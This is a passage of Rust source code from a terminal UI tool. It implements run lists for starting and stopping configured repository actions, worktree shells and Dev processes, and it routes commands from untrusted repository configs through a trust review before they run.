//! Run lists. Not in the TS: one per thing that runs, each following one rule: Enter starts what is stopped and shows
//! what runs, and x twice ([`crate::press_again`]) stops the selected row.
//!
//! - `r`: the actions (named commands from the settings), one at a time per worktree. The last one's output shows
//!   under the list, live while it runs (J/K scroll it), and `o` (or Enter on the running one) opens it full screen.
//!   Untrusted repository actions are reviewed when chosen.
//! - `T` on the Terminal tab: the worktree's shells, then `+ New shell` (at most [`MAX_SHELLS`]). x twice closes an
//!   extra shell, or restarts the first one, killing whatever is stuck in it.
//! - `T` on the Dev tab: Dev's named processes (`devCommand` as a map), to start or stop one alone. `D` starts and
//!   stops them all.

use std::rc::Rc;

use ratatui::buffer::Buffer;
use ratatui::layout::Rect;

use deckhand_client::live::LiveClient;
use deckhand_core::detail_texts::{ProjectAction, project_actions};
use deckhand_core::display::{DetailLine, HintPart, MenuItem, MenuPaneLine, RowStatus, THEME, error_message};
use deckhand_core::key::Input;
use deckhand_protocol::data::{ActionRecord, AttachTarget, ProjectInfo, RightPaneTab};

use crate::app::modes::browse::{dev_elsewhere, keep_newer_dev, stopped_elsewhere, upsert_dev_running};
use crate::app::state::{ActionProject, App, AppAction, AppCallback, Mode, ReviewLabels, ReviewSkip};
use crate::app::{ProjectFn, ReviewOptions, hint_short, truthy};
use crate::keymap::{Binding, HelpRef, KeySpec, Keymap, NamedKey};
use crate::panes::dev::{dev_cell_size, dev_processes};
use crate::panes::menu::{
    MenuDetailsProps, MenuPaneDetails, MenuPaneProps, menu_details_rows, menu_pane_budget, menu_pane_height,
    render_menu_dialog,
};
use crate::panes::terminal::{MAX_SHELLS, TerminalView, shell_label, shells};
use crate::primitives::{dialog_height, dialog_max_height, dialog_min_height, dialog_width};

/// Not in the TS: which run list is open.
#[derive(Clone, Copy, Debug, Default, PartialEq, Eq)]
pub enum RunListKind {
    /// `r`: the actions.
    #[default]
    Actions,
    /// `T` on the Terminal tab (or any tab but Dev): the worktree's shells.
    Shells,
    /// `T` on the Dev tab: Dev's named processes.
    DevProcesses,
}

/// pick-action keys.
pub static KEYMAP: Keymap = &[
    Binding {
        keys: &[
            KeySpec::Char("j"),
            KeySpec::Char("k"),
            KeySpec::Char("g"),
            KeySpec::Char("G"),
            KeySpec::Named(NamedKey::Up),
            KeySpec::Named(NamedKey::Down),
            KeySpec::Named(NamedKey::Home),
            KeySpec::Named(NamedKey::End),
        ],
        action: "move through the rows",
        help: HelpRef::Hidden("moving through a menu is what its on-screen hints say"),
    },
    Binding {
        keys: &[KeySpec::Char("x")],
        action: "twice: stop the selected row, close a shell or restart the first one",
        help: HelpRef::Topic("Dev & actions"),
    },
    Binding {
        keys: &[KeySpec::Named(NamedKey::Return)],
        action: "start what is stopped, show what runs, or open another shell",
        help: HelpRef::Topic("Dev & actions"),
    },
    Binding {
        keys: &[KeySpec::Char("o")],
        action: "open the running action full screen",
        help: HelpRef::Topic("Dev & actions"),
    },
    Binding {
        keys: &[
            KeySpec::Named(NamedKey::Escape),
            KeySpec::Char("h"),
            KeySpec::Named(NamedKey::Left),
        ],
        action: "close the run list",
        help: HelpRef::Hidden("the pane's own hint says esc cancels"),
    },
    crate::keymap::SCROLL_DIALOG,
];

/// TS: r in browse: the actions of the selected session's repository (the last one watched first).
pub fn open_run_list(app: &mut App) {
    open_list(app, RunListKind::Actions);
}

/// Not in the TS: T in browse: the shells of the selected session's worktree, or on the Dev tab its Dev processes.
pub fn open_tab_list(app: &mut App) {
    let Some(session) = app.selected_session() else {
        return;
    };
    if crate::app::modes::browse::workspace_of(&session).is_none() {
        app.set_error(Some(format!(
            "No shells or Dev here: {}",
            deckhand_core::workspace::no_workspace_reason(&session)
        )));
        return;
    }
    open_list(
        app,
        if app.browse.active_tab == RightPaneTab::Dev {
            RunListKind::DevProcesses
        } else {
            RunListKind::Shells
        },
    );
}

/// Opens the `kind` run list for the selected session, once its repository config is read (and, for actions and
/// Dev, the worktree's last action and Dev watched, so a row's state does not change under it just after it opens).
fn open_list(app: &mut App, kind: RunListKind) {
    let session = app.selected_session();
    let session_id = session.as_ref().map(|session| session.id.clone());
    let action_cwd = session
        .as_ref()
        .map_or_else(|| app.props.cwd.clone(), |session| session.cwd.clone());
    let watched_id = session_id.clone();
    let cwd = action_cwd.clone();
    let resume: AppAction<Option<ProjectInfo>> = Rc::new(move |app: &mut App, project: Option<ProjectInfo>| {
        let Some(project) = project else {
            return;
        };
        if kind == RunListKind::DevProcesses
            && dev_processes(&app.panes.dev).is_none()
            && project.effective.dev_processes().is_none()
        {
            app.set_status(Some(
                "Dev runs one command: D starts or stops it (a devCommand with several processes lists them here)"
                    .to_owned(),
            ));
            return;
        }
        app.action_picker.action_project = Some(ActionProject {
            project,
            cwd: cwd.clone(),
            session_id: session_id.clone(),
        });
        app.action_picker.kind = kind;
        // Not in the TS: on the row that matters: the last action that ran here (its output shows), or the Dev process
        // selected on the Dev tab.
        app.action_picker.action_index = match kind {
            RunListKind::Actions => {
                let last = &app.panes.action;
                let mine = last.session_id.is_some() && last.session_id == session_id;
                let actions = project_actions(app.action_picker.action_project.as_ref().map(|p| &p.project));
                actions
                    .iter()
                    .position(|action| mine && last.name.as_deref() == Some(action.name.as_str()))
                    .unwrap_or(0)
            }
            RunListKind::DevProcesses => app
                .selected_dev_process()
                .and_then(|selected| {
                    app.run_list_processes()
                        .iter()
                        .position(|process| process.name == selected.name)
                })
                .unwrap_or(0),
            RunListKind::Shells => 0,
        };
        app.action_picker.output_scroll = 0;
        app.action_picker.press_again.clear();
        app.set_mode(Mode::PickAction);
    });
    let options = ReviewOptions {
        required: true,
        gate: Some(Rc::new(|_: &ProjectInfo| false)),
        ..ReviewOptions::default()
    };
    if let (Some(client), Some(id), true) = (
        app.client(),
        watched_id.as_ref().filter(|id| !id.is_empty()),
        truthy(app.selected_workspace().as_ref()),
    ) {
        let layout = app.layout();
        let action = client.watch_action(Some(id), i64::from(output_cols(app)), i64::from(layout.preview_rows));
        let (cols, rows) = dev_size(app, dev_processes(&app.panes.dev).map_or(0, <[_]>::len));
        let dev = client.watch_dev(Some(id), i64::from(cols), i64::from(rows));
        // Busy (as reading the project is next): keys wait, the footer says it is working.
        app.set_busy(true);
        let task = app.dispatch().spawn(
            async move { (action.await, dev.await) },
            move |app: &mut App, (action, dev)| {
                if let Ok(record) = action
                    && record.session_id == app.selected_id_ref()
                {
                    app.panes.action = record;
                }
                if let Ok(record) = dev
                    && record.session_id == app.selected_id_ref()
                {
                    app.panes.dev = record;
                }
                app.set_busy(false);
                app.review_then(&action_cwd, Some(resume), options);
            },
        );
        drop(task);
        return;
    }
    app.review_then(&action_cwd, Some(resume), options);
}

/// Not in the TS: the columns an action runs at: the width its output has under the run list (the dialog, less its
/// border and padding and the output box's), so a line printed to the full width shows whole.
pub fn output_cols(app: &App) -> u16 {
    let layout = app.layout();
    let bounds = Rect::new(0, 0, layout.preview_width, layout.content_height);
    dialog_width(bounds).saturating_sub(8).max(20)
}

/// The size of each Dev PTY with `count` named processes (the preview's size for a single command).
fn dev_size(app: &App, count: usize) -> (u16, u16) {
    let layout = app.layout();
    if count == 0 {
        return (layout.preview_cols, layout.preview_rows);
    }
    dev_cell_size(layout.pane_inner_width, layout.pane_inner_height, count)
}

/// Not in the TS: Enter on a stopped Dev process: starts it alone, after reviewing the repository's devCommand when it
/// is not trusted yet (as `D` does), then shows it on the Dev tab.
fn start_dev_process_reviewed(app: &mut App, name: &str, count: usize) {
    let Some(cwd) = app.selected_session().map(|session| session.cwd) else {
        return;
    };
    let name = name.to_owned();
    let resume: AppAction<Option<ProjectInfo>> = Rc::new(move |app: &mut App, _: Option<ProjectInfo>| {
        app.set_mode(Mode::PickAction);
        start_dev_process(app, &name, false, count);
    });
    let options = ReviewOptions {
        back: Some(Rc::new(|app: &mut App| app.set_mode(Mode::PickAction))),
        gate: Some(Rc::new(|project: &ProjectInfo| {
            project.needs_review
                && project
                    .project
                    .config
                    .dev_command
                    .as_ref()
                    .is_some_and(|dev| dev.text() != Some(""))
        })),
        labels: Some(Rc::new(|_: &ProjectInfo| ReviewLabels {
            enter: Some(hint_short("enter trust & start", "enter trust")),
            skip: None,
        })),
        purpose: Some(Rc::new(|_: &ProjectInfo| {
            "About to start a Dev process from the repository devCommand".to_owned()
        })),
        ..ReviewOptions::default()
    };
    app.review_then(&cwd, Some(resume), options);
}

/// Not in the TS: starts Dev process `name` alone (or restarts it while it runs), then shows it on the Dev tab.
fn start_dev_process(app: &mut App, name: &str, running: bool, count: usize) {
    let (Some(client), Some(session)) = (app.client(), app.selected_session()) else {
        return;
    };
    app.set_busy(true);
    app.set_error(None);
    let (cols, rows) = dev_size(app, count);
    let elsewhere = dev_elsewhere(app, &session);
    let updates = app.panes.dev_updates;
    let reply = client.start_dev_process(&session.id, Some(name), running, i64::from(cols), i64::from(rows));
    let name = name.to_owned();
    let task = app.dispatch().spawn(reply, move |app: &mut App, result| {
        match result {
            Ok(next) => {
                let live = next.live;
                let live = keep_newer_dev(app, next, updates).unwrap_or(live);
                app.panes.dev_process = Some(name.clone());
                upsert_dev_running(app, &session, live);
                app.set_active_tab(RightPaneTab::Dev);
                if app.mode == Mode::PickAction {
                    app.set_mode(Mode::Browse);
                }
                let verb = if running { "Restarted" } else { "Started" };
                app.set_status(Some(format!(
                    "{verb} {name}{} · T lists the processes, D stops them all",
                    stopped_elsewhere(&elsewhere)
                )));
            }
            Err(error) => app.set_error(Some(error_message(&error))),
        }
        app.set_busy(false);
    });
    drop(task);
}

/// Not in the TS: x twice on a running Dev process: stops it (the other processes keep running).
fn stop_dev_process(app: &mut App, name: &str) {
    let (Some(client), Some(session)) = (app.client(), app.selected_session()) else {
        return;
    };
    app.set_busy(true);
    let reply = client.stop_dev_process(&session.id, Some(name));
    let name = name.to_owned();
    let task = app.dispatch().spawn(reply, move |app: &mut App, result| {
        match result {
            Ok(()) => app.set_status(Some(format!("Stopped {name}"))),
            Err(error) => app.set_error(Some(error_message(&error))),
        }
        app.set_busy(false);
    });
    drop(task);
}

/// Not in the TS: x twice on the first shell: restarts it (stopping everything running in it), then shows it on the
/// Terminal tab.
fn restart_shell(app: &mut App, shell: &ShellRow) {
    let (Some(client), Some(session)) = (app.client(), app.selected_session()) else {
        return;
    };
    app.set_busy(true);
    app.set_error(None);
    let layout = app.layout();
    let reply = client.restart_terminal(
        &session.id,
        (shell.id != 0).then_some(shell.id),
        i64::from(layout.preview_cols),
        i64::from(layout.preview_rows),
    );
    let (id, label) = (shell.id, shell.label.to_lowercase());
    let task = app.dispatch().spawn(reply, move |app: &mut App, result| {
        match result {
            Ok(record) => show_shell(app, record, id, format!("Restarted the {label}")),
            Err(error) => app.set_error(Some(error_message(&error))),
        }
        app.set_busy(false);
    });
    drop(task);
}

/// Not in the TS: Enter on `+ New shell`: another shell in the worktree, shown on the Terminal tab.
fn open_shell(app: &mut App) {
    let (Some(client), Some(session)) = (app.client(), app.selected_session()) else {
        return;
    };
    app.set_busy(true);
    app.set_error(None);
    let layout = app.layout();
    let reply = client.new_terminal(
        &session.id,
        i64::from(layout.preview_cols),
        i64::from(layout.preview_rows),
    );
    let task = app.dispatch().spawn(reply, move |app: &mut App, result| {
        match result {
            Ok(record) => {
                // Ids only grow: the newest shell has the largest.
                let id = shells(&record).iter().map(|shell| shell.id).max().unwrap_or(0);
                let label = shell_label(&record, id);
                show_shell(app, record, id, format!("Opened {label} · → types into it, v switches"));
            }
            Err(error) => app.set_error(Some(error_message(&error))),
        }
        app.set_busy(false);
    });
    drop(task);
}

/// Not in the TS: x twice on an extra shell: closes it (stopping everything running in it).
fn close_shell(app: &mut App, shell: &ShellRow) {
    let (Some(client), Some(session)) = (app.client(), app.selected_session()) else {
        return;
    };
    app.set_busy(true);
    app.set_error(None);
    let reply = client.close_terminal(&session.id, shell.id);
    let label = shell.label.to_lowercase();
    let task = app.dispatch().spawn(reply, move |app: &mut App, result| {
        match result {
            Ok(record) => {
                if record.session_id == app.selected_id_ref() {
                    app.panes.terminal = record;
                }
                app.action_picker.action_index = app.action_picker.action_index.saturating_sub(1);
                app.set_status(Some(format!("Closed {label}")));
            }
            Err(error) => app.set_error(Some(error_message(&error))),
        }
        app.set_busy(false);
    });
    drop(task);
}

/// Shows shell `id` of `record` on the Terminal tab, back on the session list.
fn show_shell(app: &mut App, record: deckhand_protocol::data::TerminalRecord, id: i64, status: String) {
    if record.session_id == app.selected_id_ref() {
        app.panes.terminal = record;
    }
    app.set_active_tab(RightPaneTab::Terminal);
    app.panes.terminal_view = TerminalView::Shell(id);
    if app.mode == Mode::PickAction {
        app.set_mode(Mode::Browse);
    }
    app.set_status(Some(status));
}

/// TS: the `run` closure of a picked action: starts it on the daemon. Not in the TS: its output shows under the run
/// list, which stays open.
fn run_picked(app: &mut App, client: &Rc<LiveClient>, session_id: &str, name: &str, cols: i64, rows: i64) {
    app.set_busy(true);
    let reply = client.run_action(session_id, name, cols, rows);
    let task = app.dispatch().spawn(reply, |app: &mut App, result| {
        match result {
            Ok(record) => {
                app.panes.action = record;
                app.action_picker.output_scroll = 0;
            }
            Err(error) => app.set_error(Some(error_message(&error))),
        }
        app.set_busy(false);
    });
    drop(task);
}

/// TS: Enter on an action: run it, after reviewing it first when it comes from an untrusted repository config.
fn run_action_row(app: &mut App, picked: &ProjectAction, action_project: &ActionProject) {
    let client = app.client();
    let session_id = action_project.session_id.clone();
    let (Some(client), Some(session_id)) = (client, session_id.filter(|id| !id.is_empty())) else {
        app.set_error(Some("select a session to run project actions".to_owned()));
        return;
    };
    let layout = app.layout();
    let (cols, rows) = (i64::from(output_cols(app)), i64::from(layout.preview_rows));
    let name = picked.name.clone();
    let run: AppCallback = {
        let name = name.clone();
        // Back on the list (after a review too), where its output shows.
        Rc::new(move |app: &mut App| {
            app.set_mode(Mode::PickAction);
            run_picked(app, &client, &session_id, &name, cols, rows);
        })
    };
    if !picked.needs_trust {
        run(app);
        return;
    }
    // An untrusted repository action is reviewed now, right before it would run; Esc returns to the list.
    let back: AppCallback = Rc::new(|app: &mut App| app.set_mode(Mode::PickAction));
    let resume: AppAction<Option<ProjectInfo>> = {
        let run = Rc::clone(&run);
        Rc::new(move |app: &mut App, _: Option<ProjectInfo>| run(app))
    };
    let skip = if picked.fallback.is_none() {
        ReviewSkip::Cancel
    } else {
        let run = Rc::clone(&run);
        ReviewSkip::Run(Rc::new(move |app: &mut App, _: ProjectInfo| run(app)))
    };
    let skip_label = if picked.fallback.is_none() {
        hint_short("s cancel this run", "s cancel")
    } else {
        hint_short(&format!("s run the global {name} instead"), "s run global")
    };
    let labels = ReviewLabels {
        enter: Some(hint_short("enter trust & run", "enter trust")),
        skip: Some(skip_label),
    };
    let purpose = format!("About to run the repository action {name}: {}", picked.command);
    let options = ReviewOptions {
        back: Some(back),
        skip,
        labels: Some(Rc::new(move |_: &ProjectInfo| labels.clone()) as ProjectFn<ReviewLabels>),
        purpose: Some(Rc::new(move |_: &ProjectInfo| purpose.clone()) as ProjectFn<String>),
        ..ReviewOptions::default()
    };
    app.review_then(&action_project.cwd, Some(resume), options);
}

/// Not in the TS: `o` (or Enter on the running action): the running action full screen.
fn attach_action(app: &mut App) {
    let Some(session) = app.selected_session() else {
        return;
    };
    if !app.panes.action.live {
        app.set_status(Some("Nothing runs: Enter runs the selected action".to_owned()));
        return;
    }
    app.attach_to(&session, AttachTarget::Action);
}

/// TS: the pick-action branch of the useTerminalInput handler.
pub fn handle_pick_action(app: &mut App, input: &Input) {
    let key = &input.key;
    let text = input.input.as_str();
    let kind = app.action_picker.kind;
    let action_project = app.action_picker.action_project.clone();
    let actions = project_actions(action_project.as_ref().map(|project| &project.project));
    let review_session_id = action_project.as_ref().and_then(|project| project.session_id.clone());
    let processes = app.run_list_processes();
    let shells = app.run_list_shells();
    let can_open = shells.len() < MAX_SHELLS;
    let rows = match kind {
        RunListKind::Actions => actions.len(),
        RunListKind::Shells => shells.len() + usize::from(can_open),
        RunListKind::DevProcesses => processes.len(),
    };
    let last = rows.saturating_sub(1);
    let index = app.action_picker.action_index;
    // Not in the TS: h and ← close it too, as they go back from every pane.
    if key.escape || key.left_arrow || text == "h" {
        app.set_mode(Mode::Browse);
        return;
    }
    // J/K (PgUp/PgDn) scroll the action's output, counted from its end.
    if let Some(up) = crate::keymap::dialog_scroll(input) {
        let page = app.action_picker.output_page.max(1);
        let scroll = &mut app.action_picker.output_scroll;
        *scroll = if up {
            (*scroll + page).min(app.action_picker.output_max)
        } else {
            scroll.saturating_sub(page)
        };
        return;
    }
    let moved = |app: &mut App, to: usize| {
        if app.action_picker.action_index != to {
            app.action_picker.action_index = to;
            app.action_picker.output_scroll = 0;
        }
    };
    if key.up_arrow || text == "k" {
        moved(app, index.saturating_sub(1));
    }
    if key.down_arrow || text == "j" {
        moved(app, last.min(index + 1));
    }
    if text == "g" || key.home {
        moved(app, 0);
    }
    if text == "G" || key.end {
        moved(app, last);
    }
    let armed = app.action_picker.press_again.take();
    if text == "o" && kind == RunListKind::Actions {
        if running_action(app, review_session_id.as_deref()).is_some() {
            attach_action(app);
        } else {
            app.set_status(Some("Nothing runs: Enter runs the selected action".to_owned()));
        }
        return;
    }
    if text != "x" {
        if !key.return_ {
            return;
        }
        match kind {
            RunListKind::Actions => {
                let Some(picked) = actions.get(index) else {
                    return;
                };
                if running_action(app, review_session_id.as_deref()) == Some(picked.name.as_str()) {
                    attach_action(app);
                } else if let Some(action_project) = action_project.as_ref() {
                    run_action_row(app, picked, action_project);
                }
            }
            RunListKind::Shells => {
                if let Some(shell) = shells.get(index) {
                    show_running_shell(app, shell.id);
                } else if can_open && index == shells.len() {
                    open_shell(app);
                }
            }
            RunListKind::DevProcesses => {
                let Some(process) = processes.get(index) else {
                    return;
                };
                if process.running {
                    app.panes.dev_process = Some(process.name.clone());
                    app.set_active_tab(RightPaneTab::Dev);
                    app.set_mode(Mode::Browse);
                } else {
                    start_dev_process_reviewed(app, &process.name, processes.len());
                }
            }
        }
        return;
    }
    // x: what the selected row would stop, and its key (what a second x must land on).
    let target = match kind {
        RunListKind::Actions => actions
            .get(index)
            .filter(|picked| running_action(app, review_session_id.as_deref()) == Some(picked.name.as_str()))
            .map(|picked| (picked.name.clone(), format!("stops {}", picked.name))),
        RunListKind::Shells => shells.get(index).map(|shell| {
            let name = shell_noun(&shell.label);
            (
                format!("__shell:{}", shell.id),
                if shell.id == 0 {
                    format!("restarts {name}")
                } else {
                    format!("closes {name}")
                },
            )
        }),
        RunListKind::DevProcesses => processes
            .get(index)
            .filter(|process| process.running)
            .map(|process| (format!("__dev:{}", process.name), format!("stops {}", process.name))),
    };
    let Some((row_key, what)) = target else {
        app.set_status(Some("Nothing runs on this row".to_owned()));
        return;
    };
    if armed.as_deref() != Some(row_key.as_str()) {
        app.action_picker.press_again.arm(row_key);
        app.set_status(Some(format!("x again {what}")));
        return;
    }
    match kind {
        RunListKind::Actions => {
            if let Some(session_id) = review_session_id.filter(|id| !id.is_empty()) {
                stop_running_action(app, &session_id);
            }
        }
        RunListKind::Shells => {
            if let Some(shell) = shells.get(index) {
                if shell.id == 0 {
                    restart_shell(app, shell);
                } else {
                    close_shell(app, shell);
                }
            }
        }
        RunListKind::DevProcesses => {
            if let Some(process) = processes.get(index) {
                stop_dev_process(app, &process.name);
            }
        }
    }
}

/// A shell's row label in a sentence: `the shell` when it is the only one, else `shell 2`.
fn shell_noun(label: &str) -> String {
    let label = label.to_lowercase();
    if label == "shell" {
        "the shell".to_owned()
    } else {
        label
    }
}

/// The action running in the worktree of `session_id` (one at a time), by name.
fn running_action<'a>(app: &'a App, session_id: Option<&str>) -> Option<&'a str> {
    let action = &app.panes.action;
    (action.live && session_id.is_some_and(|id| !id.is_empty()) && action.session_id.as_deref() == session_id)
        .then(|| action.name.as_deref().unwrap_or("action"))
}

/// Enter on a shell's row: shows that shell on the Terminal tab.
fn show_running_shell(app: &mut App, id: i64) {
    app.panes.terminal_view = TerminalView::Shell(id);
    app.set_active_tab(RightPaneTab::Terminal);
    app.set_mode(Mode::Browse);
}

/// x twice on the running action's row: stops it.
fn stop_running_action(app: &mut App, session_id: &str) {
    let Some(client) = app.client() else { return };
    app.set_busy(true);
    let name = app.panes.action.name.clone().unwrap_or_else(|| "the action".to_owned());
    let reply = client.stop_action(session_id);
    let task = app.dispatch().spawn(reply, move |app: &mut App, result| {
        match result {
            Ok(()) => app.set_status(Some(format!("Stopped {name}"))),
            Err(error) => app.set_error(Some(error_message(&error))),
        }
        app.set_busy(false);
    });
    drop(task);
}

/// Not in the TS: the row of one of the worktree's shells (`Shell`, or `Shell 2` with several).
#[derive(Clone, Debug, Default, PartialEq, Eq)]
pub struct ShellRow {
    pub id: i64,
    pub label: String,
}

/// Not in the TS: the row of one named Dev process.
#[derive(Clone, Debug, Default, PartialEq, Eq)]
pub struct DevProcessRow {
    pub name: String,
    pub command: String,
    pub running: bool,
}

/// TS: app.tsx ActionPickerPane props.
#[derive(Clone, Copy, Debug)]
pub struct ActionPickerPaneProps<'a> {
    pub kind: RunListKind,
    pub project: Option<&'a ProjectInfo>,
    /// The worktree's last action, when it belongs to the picker's session.
    pub last: Option<&'a ActionRecord>,
    /// Not in the TS: Dev's named processes.
    pub processes: &'a [DevProcessRow],
    /// Not in the TS: the worktree's shells.
    pub shells: &'a [ShellRow],
    pub selected_index: usize,
    /// Not in the TS: how far the last action's output is scrolled up from its end.
    pub output_scroll: usize,
}

/// How the last action's output was drawn: what J/K scroll by and how far.
#[derive(Clone, Copy, Debug, Default, PartialEq, Eq)]
pub struct OutputView {
    pub page: usize,
    pub max: usize,
}

/// A details line with a color.
fn colored(text: String, color: &'static str) -> DetailLine {
    DetailLine {
        text,
        color: Some(color),
        ..DetailLine::default()
    }
}

/// A details line cut instead of wrapped.
fn cut(text: String, color: Option<&'static str>) -> DetailLine {
    DetailLine {
        text,
        color,
        nowrap: Some(true),
        ..DetailLine::default()
    }
}

/// An action's state, as the run list says it (`● running`, `✓ exit 0`, `✗ exit 1`, ...).
fn action_state(action: &ActionRecord) -> RowStatus {
    let status = crate::panes::terminal::action_status(action);
    let color = if action.live || status.text.starts_with('✓') {
        THEME.success
    } else if status.text.starts_with('✗') {
        THEME.error
    } else {
        THEME.muted
    };
    RowStatus {
        text: status.text,
        color: Some(color),
    }
}

/// The run list's content for `props`' selection (a MenuPane's, owned), with `output_rows` rows for the selected
/// action's output (none when measuring).
struct RunList {
    title: &'static str,
    subtitle: Vec<MenuPaneLine>,
    items: Vec<MenuItem>,
    details: Option<MenuPaneDetails>,
    hint: Vec<HintPart>,
    empty: &'static str,
    output: OutputView,
}

impl RunList {
    fn pane(&self, selected: usize) -> MenuPaneProps<'_> {
        MenuPaneProps {
            title: self.title,
            subtitle: &self.subtitle,
            items: &self.items,
            selected,
            details: self.details.as_ref(),
            empty: Some(self.empty),
            hint: &self.hint,
            label_width: None,
        }
    }
}

/// TS: app.tsx ActionPickerPane (a MenuPane), as a dialog. With an action's output to show it is as tall as it gets,
/// the output under the list; otherwise as tall as its tallest row's details need, so it keeps its size as the
/// selection moves. Returns how the output was drawn.
pub fn render_action_picker_pane(props: &ActionPickerPaneProps<'_>, buf: &mut Buffer, area: Rect) -> OutputView {
    let width = usize::from(dialog_width(area));
    let with_output = props.kind == RunListKind::Actions && props.last.is_some();
    let height = if with_output {
        dialog_max_height(area)
    } else {
        let count = run_list(props, None).items.len().max(1);
        (0..count)
            .map(|index| {
                let other = ActionPickerPaneProps {
                    selected_index: index,
                    ..*props
                };
                let list = run_list(&other, None);
                // The pane's height counts its border; the dialog's rows do not.
                dialog_height(area, menu_pane_height(&list.pane(index), width).saturating_sub(2), 0)
            })
            .max()
            .unwrap_or_else(|| dialog_min_height(area))
    };
    // The rows the details box gets in a pane this tall, less its border, its title and the lines above the output.
    let measured = run_list(props, Some(0));
    let budget = menu_pane_budget(
        measured.subtitle.len(),
        measured.items.len(),
        true,
        usize::from(height.saturating_sub(2)),
    );
    // The rows above the output as drawn: a long line (an untrusted action's warning) wraps.
    let above = measured.details.as_ref().map_or(0, |details| {
        menu_details_rows(
            &MenuDetailsProps {
                title: &details.title,
                lines: &details.lines,
                rows: None,
            },
            width.saturating_sub(4),
        )
        .len()
        .saturating_sub(1)
    });
    let output_rows = budget.details_rows.saturating_sub(3 + above);
    let list = run_list(props, Some(output_rows));
    render_menu_dialog(&list.pane(props.selected_index), buf, area, height);
    list.output
}

/// The run list's content (TS: ActionPickerPane's body).
fn run_list(props: &ActionPickerPaneProps<'_>, output_rows: Option<usize>) -> RunList {
    match props.kind {
        RunListKind::Actions => actions_list(props, output_rows),
        RunListKind::Shells => shells_list(props),
        RunListKind::DevProcesses => processes_list(props),
    }
}

fn actions_list(props: &ActionPickerPaneProps<'_>, output_rows: Option<usize>) -> RunList {
    let actions = project_actions(props.project);
    let selected = actions.get(props.selected_index);
    let last = props.last;
    let last_name = last.map(|last| last.name.clone().unwrap_or_else(|| "action".to_owned()));
    let running_name = last.filter(|last| last.live).and(last_name.clone());
    let untrusted = actions.iter().any(|action| action.needs_trust);
    let subtitle = vec![if untrusted {
        MenuPaneLine {
            text: "\"needs trust\": from deckhand.json, reviewed first".to_owned(),
            color: Some(THEME.warn),
        }
    } else {
        MenuPaneLine {
            text: "Your actions, one at a time per worktree (global defaults and repository)".to_owned(),
            color: None,
        }
    }];
    let items = actions
        .iter()
        .map(|action| MenuItem {
            key: action.name.clone(),
            label: action.name.clone(),
            description: Some(action.command.clone()),
            status: if last_name.as_deref() == Some(action.name.as_str()) {
                last.map(action_state)
            } else {
                action.needs_trust.then(|| RowStatus {
                    text: "· needs trust".to_owned(),
                    color: Some(THEME.warn),
                })
            },
            ..MenuItem::default()
        })
        .collect();
    let mut output = OutputView::default();
    let details = selected.map(|selected| {
        let mut lines = vec![cut(format!("$ {}", selected.command), Some(THEME.active))];
        if selected.needs_trust {
            let fallback = match selected.fallback.as_ref() {
                Some(fallback) if !fallback.is_empty() => {
                    format!(" (s runs the global {} instead: {fallback})", selected.name)
                }
                _ => String::new(),
            };
            lines.push(colored(
                format!(
                    "From this repo's deckhand.json, not trusted yet: Enter shows it for review before anything runs{fallback}."
                ),
                THEME.warn,
            ));
        }
        let shows_last = last_name.as_deref() == Some(selected.name.as_str());
        match (&running_name, last) {
            (Some(name), _) if *name != selected.name => lines.push(colored(
                format!("{name} is still running in this worktree: x twice on its row stops it, then run another."),
                THEME.warn,
            )),
            (_, Some(record)) if shows_last => {
                // Its output, newest at the bottom; J/K scroll it up and back.
                let text = if record.content.is_empty() {
                    if record.live { "Running…" } else { "(no output)" }
                } else {
                    record.content.as_str()
                };
                let all: Vec<&str> = text.trim_end_matches('\n').split('\n').collect();
                let rows = output_rows.unwrap_or(all.len()).max(1);
                let max = all.len().saturating_sub(rows);
                let scroll = props.output_scroll.min(max);
                let end = all.len() - scroll;
                let start = end.saturating_sub(rows);
                output = OutputView { page: rows, max };
                if output_rows.is_some() {
                    lines.extend(all[start..end].iter().map(|line| cut((*line).to_owned(), None)));
                }
            }
            _ => lines.push(DetailLine {
                text: "Enter runs it in this worktree, in its own process (your shells and Dev keep running); its output shows here.".to_owned(),
                ..DetailLine::default()
            }),
        }
        let title = match last.filter(|_| shows_last) {
            Some(record) if output.max > 0 => format!(
                "{} · {}{}",
                selected.name,
                action_state(record).text,
                if props.output_scroll > 0 { " · ↑ scrolled, J for newer" } else { " · K for older" }
            ),
            Some(record) => format!("{} · {}", selected.name, action_state(record).text),
            None => selected.name.clone(),
        };
        MenuPaneDetails { title, lines }
    });
    let on_running = selected.is_some_and(|selected| running_name.as_deref() == Some(selected.name.as_str()));
    let mut hint = vec![HintPart::from(if on_running {
        "enter full screen"
    } else if selected.is_some_and(|selected| last_name.as_deref() == Some(selected.name.as_str())) {
        "enter run again"
    } else {
        "enter run"
    })];
    if on_running {
        hint.push(HintPart::from("x stop"));
    }
    if output.max > 0 {
        hint.push(HintPart::from("J/K scroll"));
    }
    hint.push(HintPart::from("esc close"));
    RunList {
        title: "Run",
        subtitle,
        items,
        details,
        hint,
        empty: "No actions configured (C → Settings › Actions adds one)",
        output,
    }
}

fn shells_list(props: &ActionPickerPaneProps<'_>) -> RunList {
    // The worktree has at least its first shell.
    let first = [ShellRow {
        id: 0,
        label: "Shell".to_owned(),
    }];
    let shells = if props.shells.is_empty() {
        &first[..]
    } else {
        props.shells
    };
    let can_open = shells.len() < MAX_SHELLS;
    let on_shell = shells.get(props.selected_index);
    let on_new = can_open && props.selected_index == shells.len();
    let mut items: Vec<MenuItem> = shells
        .iter()
        .map(|shell| MenuItem {
            key: format!("__shell:{}", shell.id),
            label: shell.label.clone(),
            description: Some(if shell.id == 0 { "x restarts it" } else { "x closes it" }.to_owned()),
            ..MenuItem::default()
        })
        .collect();
    if can_open {
        items.push(MenuItem {
            key: "__new_shell".to_owned(),
            label: "+ New shell".to_owned(),
            description: Some("another shell in this worktree".to_owned()),
            ..MenuItem::default()
        });
    }
    let details = if let Some(shell) = on_shell {
        Some(MenuPaneDetails {
            title: shell.label.clone(),
            lines: vec![
                DetailLine {
                    text: if shell.id == 0 {
                        "Enter shows it. x twice stops the shell and everything running in it, then starts a fresh one. Anything that ignores the hangup is killed 2 s later."
                    } else {
                        "Enter shows it. x twice closes it, stopping everything running in it."
                    }
                    .to_owned(),
                    ..DetailLine::default()
                },
                colored(
                    "Every session in this worktree shares its shells; Dev and actions keep running.".to_owned(),
                    THEME.muted,
                ),
            ],
        })
    } else if on_new {
        Some(MenuPaneDetails {
            title: "New shell".to_owned(),
            lines: vec![
                DetailLine {
                    text: format!(
                        "Enter opens another $SHELL in this worktree, beside the others (at most {MAX_SHELLS}). The Terminal tab shows one at a time: v switches, → types into the one shown."
                    ),
